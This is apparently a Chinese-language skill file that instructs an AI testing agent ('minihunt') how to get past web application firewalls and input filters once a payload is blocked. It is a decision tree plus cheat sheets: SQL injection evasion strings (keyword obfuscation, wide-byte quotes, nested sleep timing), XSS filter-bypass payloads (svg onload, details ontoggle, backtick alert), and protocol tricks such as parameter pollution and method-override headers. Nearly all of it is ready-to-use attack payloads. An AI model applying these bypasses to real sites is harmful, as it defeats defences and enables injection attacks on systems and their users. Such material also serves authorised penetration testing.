---
name: minihunt-test-waf-bypass
description: WAF与过滤绕过：payload被拦后的系统化绕过（解析差异、SQLi/XSS绕过表、编码逃逸）。
mcps: minihunt
---

# WAF与过滤绕过决策树

任何 payload 被拦截（WAF/过滤/业务校验）时，按本决策树系统化绕过，不盲目换 payload。

【拦截分析三问】
Q1 防护组件与后端解析是否一致（前置 WAF vs 源站框架）？→ WAF 拦走协议层（HPP/Chunked/大小写/Content-Type 变体），应用拦走编码/语义层
Q2 防护是否覆盖所有 corner case？→ 双编码、混合大小写、超长填充
Q3 防护是否覆盖所有入口？→ Header/Cookie/HPP/非常规参数位注入
先看拦截响应特征判断是 WAF（统一拦截页）还是应用（业务报错），再选维度。

【SQLi 绕过表】
- 关键字：大小写 UnIoN SeLeCt；双写 UNunionION SELselectECT；注释插入 un/**/ion；MySQL 内联注释 /*!50000union*/；|| 代 OR、&& 代 AND；LIKE/REGEXP/IN/BETWEEN 代等号；mid/substr/left 互换
- 空格：/**/、%09、%0a、%0d、括号嵌套 select(user)from(dual)、URL 位用 +
- 引号：0x hex 字面量、char()、GBK 宽字节 %df%27
- 数字型免引号：id=1 AND 1=1 直接可用
- sleep 被禁：双层延时 (select(2)from(select(sleep(8)))v)、CASE WHEN 条件延时；MSSQL WAITFOR DELAY

【XSS 绕过表】
- 标签：<script/x>、<svg/onload>、<details open ontoggle>、<input autofocus onfocus>、罕见事件 onanimationend/ontouchstart/onauxclick（越罕见越能过 WAF）
- 括号：alert`1` 模板字符串、throw onerror=alert,1、Function 构造器、String.fromCharCode
- 上下文逃逸：HTML 实体 &#x3c;、JS 字符串位用 Unicode 转义、URL 位 data:/base64

【协议层】
- 参数污染 HPP：?id=1&id=10086（WAF 取第一个、后端取最后一个）
- Content-Type 变换：json → form → text/plain（路由与解析差异）
- 方法覆盖：X-HTTP-Method-Override 头

【纪律】每维度最多 3 轮变体，绕不过记录拦截特征后换入口（如 mcp__minihunt__wx_request 逻辑层路径），不硬耗；绕过成功 report_finding 的 detail 里注明绕过手法（这是独立于漏洞本身的加分发现）。
